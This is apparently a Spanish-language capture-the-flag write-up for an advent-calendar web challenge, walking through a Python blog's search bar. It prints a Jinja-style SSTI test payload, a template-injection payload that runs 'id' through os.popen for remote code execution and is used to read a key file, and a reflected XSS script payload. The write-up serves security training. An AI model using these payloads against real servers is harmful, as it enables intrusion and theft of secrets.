---
layout: challenge
title: "Day 6 · Se filtran datos de los elfos por la dark web"
date: 2026-12-06
category: web
difficulty: easy 
tags: [ssti]
---

---

Vamos a ver la aplicación web:

![](/assets/images/competitions/calendario-adviento-securo-2026/dia6/1.png)

Vemos que se trata de un blog con varios artículos científicos. Vemos que tenemos una barra de búsqueda, vamos a poner cualquier input:

![](/assets/images/competitions/calendario-adviento-securo-2026/dia6/2.png)

Enumerando la aplicación podemos ver que está programada en Python:

![](/assets/images/competitions/calendario-adviento-securo-2026/dia6/3.png)

Vamos a probar un SSTI:

*Payload*:

{% raw %}
```python
{{ 7 * 7 }}
```
{% endraw %}

![](/assets/images/competitions/calendario-adviento-securo-2026/dia6/4.png)


Vemos que es vulnerable, vamos a probar el siguiente payload para lograr un RCE:

{% raw %}
```python
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
```
{% endraw %}

![](/assets/images/competitions/calendario-adviento-securo-2026/dia6/5.png)

Vemos que podemos ejecutar comandos en el servidor. Vamos a ver archivos existentes en el directorio:

![](/assets/images/competitions/calendario-adviento-securo-2026/dia6/6.png)

Vemos un archivo llamado `maestra.key` vamos a leerlo:

![](/assets/images/competitions/calendario-adviento-securo-2026/dia6/7.png)

## Extra

El buscador también es vulnerable a un *Reflected Cross-site Scripting:*

*Payload*
```html
<script>alert()</script>
```

![](/assets/images/competitions/calendario-adviento-securo-2026/dia6/8.png)

---